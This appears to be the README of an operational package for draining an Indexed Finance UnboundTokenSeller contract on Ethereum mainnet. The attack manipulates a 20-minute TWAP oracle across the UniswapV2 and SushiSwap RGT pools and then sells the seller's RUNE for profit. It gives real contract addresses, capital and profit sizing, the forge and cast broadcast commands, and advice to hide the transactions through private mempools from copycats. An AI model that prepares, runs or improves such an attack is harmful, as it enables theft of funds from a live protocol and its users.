# EX-36 broadcast package — Indexed Finance UnboundTokenSeller dual-venue TWAP drain (Ethereum mainnet, chain id 1)

**Read-only preparation only.** This package never broadcasts unless you pass `--broadcast` AND set `CONFIRM_BROADCAST=YES`. It reads `PRIVATE_KEY` and `RPC_URL` from the environment; no keys or key-bearing URLs are stored here. The script runs a two-phase, 20-minute non-atomic attack.

## Corrected strategy vs dossier

The dossier's PoC manipulates only the thin UniswapV2 RGT/WETH pair (`0.063342 WETH / 9,599.206 RGT`) for 20 minutes. Live state also has a SushiSwap RGT/WETH pair with `1.726338 WETH / 261,461.79 RGT` (27.25x deeper WETH) at the same spot price. An independent arbitrageur bought RGT on SushiSwap for 0.08 WETH and sold into UniV2 for 0.5216 WETH in the fork negative control (0.4416 WETH profit), collapsing the TWAP from ~81x to 1.32x and breaking the dossier's single-venue economics. This package pumps **both** RGT pools proportionally in the same transaction (Phase 1) so there is no cross-pool arbitrage, waits >=1200s, then drains the seller and exits RUNE on the deeper SushiSwap RUNE/WETH pair (`341,953.81 RUNE / 2.97753 WETH`).

## Addresses (Ethereum mainnet)

| Role | Address |
|---|---|
| DEGEN UnboundTokenSeller (proxy) | `0xBe54f877a0B4B85c01456af1ec95426C70925334` |
| Seller implementation | `0x2F0869D7AFd6638d2c83Fb2bfD79d5956D0cB952` |
| IndexedUniswapV2Oracle | `0xFa5a44D3Ba93D666Bf29C8804a36e725ecAc659A` |
| DEGEN index pool | `0x126c121f99e1E211dF2e5f8De2d96Fa36647c855` |
| RUNE | `0x3155BA85D5F96b2d030a4966AF206230e46849cb` |
| RGT | `0xD291E7a03283640FDc51b121aC401383A46cC623` |
| WETH | `0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2` |
| UniV2 factory / router | `0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f` / `0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D` |
| SushiSwap router | `0xd9e1cE17f2641f24aE83637ab66a2cca9C378B9F` |
| Sushi RGT/WETH pair | `0x18A797C7C70c1Bf22fDee1c09062aBA709caCf04` |
| Sushi RUNE/WETH pair | `0xcc39592f5cB193a70f262aA301f54DB1d600e6Da` |
| UniV2 RGT/WETH pair | `0xDc2b82Bc1106C9c5286e59344896fB0ceb932f53` |
| UniV2 RUNE/WETH pair | `0x8d2A4cC2E2cA0f7ab011b686449DC82C3aF924c7` |

## Environment variables (names only)

Required: `PRIVATE_KEY`, `RPC_URL`.
- `prepare`: optional `WUNI_WEI` (default `11000000000000000` = 0.011 WETH), `MAX_TOTAL_WEI` (default `1 ether`).
- `execute`: `ATTACKER_CONTRACT` (printed by prepare), optional `AMOUNT_OUT_RGT` (if unset, script binary-searches `calcOutGivenIn`).

Load secrets on your own machine:
```bash
set -a; . ./.env; set +a
export RPC_URL=REDACTED   # private submission (or https://rpc.mevblocker.io)
```
For a public dry-run: `RPC_URL=https://ethereum-rpc.publicnode.com`.

## Sizing (live pin 26682333, ETH $1,486.8244, gas 0.0572 gwei)

| wUni (WETH) | Total capital (WETH) | Capital USD | Gross profit (ETH) | Gas USD | Net USD |
|---|---|---|---|---|---|
| 0.004 (min viable > $5) | 0.113017 | $168.04 | 0.005691 | $1.25 | $7.21 |
| 0.011 (default/recommended) | 0.310795 | $462.10 | 0.021179 | $1.25 | $30.24 |
| 1.000 (tested max profit) | 28.254025 | $42,008.77 | 0.084328 | $1.25 | $124.13 |

All sizes drain the seller's 11,209.545628035386346553 RUNE to ~77,307 wei. The broadcast contract computes `wSushi = wUni * sushiWethReserve / uniWethReserve` and requires `msg.value = wUni + wSushi + 1e12`.

## Commands

```bash
cd execution-campaign/reports/EX-36-indexed-finance-unbound-seller-twap/broadcast

# Phase 1: dry-run (default; no broadcast) — deploys + buys both RGT pools + updatePrice
./run.sh prepare

# Phase 1 broadcast (needs gas + total capital in ETH)
export CONFIRM_BROADCAST=YES
./run.sh prepare --broadcast
# Save ATTACKER_CONTRACT from output, e.g. export ATTACKER_CONTRACT=0x...

# Wait at least 20 minutes (>=1200s) after preparedAt, then execute:
export ATTACKER_CONTRACT=0x...
./run.sh execute                 # dry-run first; checks TWAP elapsed and simulates
./run.sh execute --broadcast

# Optional emergency recover (owner only) if window missed or execute fails
cast send "$ATTACKER_CONTRACT" "recover()" --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL"
```

Direct forge equivalents:
```bash
env PHASE=prepare forge script script/IndexedFinanceTwap.s.sol:IndexedFinanceTwapScript \
  --rpc-url "$RPC_URL" [--broadcast] -vvvv
env PHASE=execute ATTACKER_CONTRACT=0x... forge script script/IndexedFinanceTwap.s.sol:IndexedFinanceTwapScript \
  --rpc-url "$RPC_URL" [--broadcast] -vvvv
```

`run.sh prepare` dry-run output includes:
```
PHASE prepare
ATTACKER_CONTRACT 0x...
preparedAt <unix>
wUniSpent 11000000000000000
wSushiSpent 299794258878676750
totalCapitalWei 310795258878676750
```
`run.sh execute` output includes TWAP elapsed >=1200, `amountOutRgt` (e.g. ~10,507,187,426,916,674,898,270 wei at recommended size), and emits `Executed(amountOutRgt, premiumRune, ethProfit)`. Expected owner profit ~0.021178554 ETH at recommended size.

## Abort conditions

- Chain id ≠ 1; missing env var; attacker ETH balance < total capital + prepare gas (broadcast only).
- `oracle.canUpdatePrice(RUNE)` or `canUpdatePrice(RGT)` false (wait for eligible hour/30-min delay).
- `ATTACKER_CONTRACT` missing/has no code/already executed; `block.timestamp < preparedAt + 1200` (wait remaining seconds) or > `preparedAt + 172800` (TWAP expired; use `recover()`).
- Seller RUNE balance zero; `calcOutGivenIn` reverts or computed D=0; RGT held < 1.05×D; `execute` reverts (atomic rollback of phase 2; phase 1 position remains recoverable via `recover()`).
- For broadcast: `CONFIRM_BROADCAST != YES`.

## Private mempool, timing and copycats

Use Flashbots Protect (`REDACTED`) or MEV Blocker (`https://rpc.mevblocker.io`) as `RPC_URL`; each phase is a separate tx sent privately via `forge script --broadcast` (or `cast send` if you extract raw tx). No atomic bundle can span the mandatory 20-minute TWAP window. Phase 1 is visible on-chain after inclusion; other RGT holders can sell into the pumped price or MEV searchers can act during the 20 minutes. Mitigations: dual-venue alignment in one tx, private submission, short window near exactly 1200s, monitor RGT price and abort/recover if it collapses. Phase 2 is atomic: either the seller drain and exits succeed in one tx, or the transaction reverts (gas loss only). Rollback: `recover()` sends all RGT/RUNE/WETH/ETH held by the attack contract back to owner if the window is missed or execution fails.

## Bridge / funding route

Ethereum mainnet only; no bridge or token acquisition required. Starting ETH is wrapped to WETH inside the contract; profit is unwrapped to native ETH and sent to owner in the same execute tx. No cross-chain deployment of Indexed Finance; no chain->ETH repatriation step.

## Files

- `run.sh` — preflight, chain-id check, dry-run default, `CONFIRM_BROADCAST` gate.
- `src/IndexedFinanceTwapAttack.sol` — two-phase attack contract with per-size reserve scaling, TWAP timing checks, atomic execute, owner-only `recover()`.
- `src/Interfaces.sol`, `src/FakeToken.sol`.
- `script/IndexedFinanceTwap.s.sol` — prepare/execute Forge script with off-chain D binary search.
- `test/IndexedSellerFork.t.sol` — original-path reproduction, min capital/profit sweep, TWAP/fair-price negative controls.
- `test/Ex36DualVenue.t.sol` — dual-venue strategy grid and SushiSwap arbitrage negative control.
- `test/IndexedTwapAttackContract.t.sol` — end-to-end test of the exact broadcast contract at min/recommended/max sizes.
- `unsigned_tx_prepare.json`, `unsigned_tx_execute.json` — sample unsigned tx JSON from dry-run (disposable sender; regenerate with your key).
- `foundry.toml`, `lib/forge-std/` (vendored dependency).
